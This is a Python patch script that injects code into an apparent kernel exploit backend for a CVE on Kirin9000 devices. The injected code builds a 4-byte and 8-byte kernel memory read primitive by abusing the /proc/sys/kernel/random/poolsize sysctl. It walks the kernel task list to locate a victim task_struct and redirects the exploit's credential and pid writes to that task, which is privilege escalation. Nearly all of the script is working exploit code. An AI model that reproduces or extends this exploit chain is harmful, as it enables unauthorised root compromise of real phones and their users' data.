#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Insert the kread helpers + task walk before `uintptr_t l5_store_target`
(which is what actually uses victim_task)."""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '            uintptr_t l5_store_target ='
assert ANCHOR in s

BLOCK = '''            /* ---- 4-byte kernel read (round 76) ----------------------------
             * Plant A in poolsize's ctl_table.data and let proc_dointvec()
             * print *(int *)A.  The erase arm's second store lands at A+8, so
             * every read point must have a disposable +8: task->comm is safe
             * (it only renames the task), task->pid is not (task+0x648 is the
             * stack canary). */
            const uintptr_t pool_data_slot = session.addresses.data_alias(
                ghostlock::kernel::KIMAGE_TEXT_BASE + 0x03b5e5f0ULL);
            const auto kread32 = [&](uintptr_t addr) -> uint32_t {
                (void) l5_write(pool_data_slot, addr, "kread: data slot");
                char buf[32] = {0};
                const int fd = open("/proc/sys/kernel/random/poolsize",
                                    O_RDONLY | O_CLOEXEC);
                if (fd < 0) return 0xffffffffU;
                const ssize_t got = read(fd, buf, sizeof(buf) - 1);
                close(fd);
                if (got <= 0) return 0xffffffffU;
                return static_cast<uint32_t>(
                    static_cast<int32_t>(strtol(buf, nullptr, 10)));
            };
            const auto kread64 = [&](uintptr_t addr) -> uintptr_t {
                const uint32_t lo = kread32(addr);
                const uint32_t hi = kread32(addr + 4);
                return (static_cast<uintptr_t>(hi) << 32) | lo;
            };
            /* Locate the victim's task_struct.  tasks.prev is the tail of the
             * circular list and fork() list_add_tail()s, so the newest task is
             * one hop from init_task; comm identifies it without touching the
             * stack canary. */
            uintptr_t victim_task = child_task;
            if (std::getenv("GLK_TASK_WALK") != nullptr) {
                const uintptr_t init_task_alias = ghostlock::profile::slide_init_task();
                uintptr_t cur = kread64(init_task_alias + 0x540) - 0x538;
                pr_info("L5 walk: init_task=0x%016zx first=0x%016zx\\n",
                        init_task_alias, cur);
                for (uint32_t hop = 0; hop < 6 && cur != 0; hop++) {
                    const uint32_t w0 = kread32(cur + ghostlock::profile::task_comm_off());
                    const uint32_t w1 = kread32(cur + ghostlock::profile::task_comm_off() + 4);
                    pr_info("L5 walk: hop %u task=0x%016zx comm=%08x %08x\\n",
                            hop, cur, w0, w1);
                    if (w0 == 0x736f6867U && w1 == 0x6661656cU) {
                        victim_task = cur;
                        pr_success("L5 walk: victim task_struct = 0x%016zx\\n", cur);
                        break;
                    }
                    cur = kread64(cur + 0x540) - 0x538;
                }
                if (victim_task == child_task) {
                    pr_warning("L5 walk: comm never matched; keeping child_task\\n");
                }
            }

'''

s = s.replace(ANCHOR, BLOCK + ANCHOR, 1)

OLD_B = '                              : child_task + ghostlock::profile::task_cred_off();'
NEW_B = '                              : victim_task + ghostlock::profile::task_cred_off();'
assert OLD_B in s
s = s.replace(OLD_B, NEW_B, 1)

OLD_C = ': l5_write(child_task + ghostlock::profile::task_pid_off(),'
NEW_C = ': l5_write(victim_task + ghostlock::profile::task_pid_off(),'
assert OLD_C in s
s = s.replace(OLD_C, NEW_C, 1)

io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('inserted before l5_store_target')
